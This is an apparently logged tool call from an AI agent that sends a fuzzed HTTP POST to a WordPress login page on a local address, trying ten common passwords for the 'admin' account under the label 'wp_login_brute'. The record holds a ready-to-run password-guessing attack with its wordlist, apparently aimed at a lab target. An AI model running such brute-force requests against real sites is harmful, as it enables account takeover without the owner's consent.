# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":10,"packet":"POST /wp-login.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: wordpress_test_cookie=WP%20Cookie%20check\r\n\r\nlog=admin\u0026pwd={{params(pwd)}}\u0026wp-submit=Log+In\u0026redirect_to=http%3A%2F%2Flocalhost%2Fwp-admin%2F\u0026testcookie=1","variables":{"pwd":["admin","password","123456","admin123","wordpress","root","qwerty","letmein","admin@123","1234"]}},"identifier":"wp_login_brute"}
```

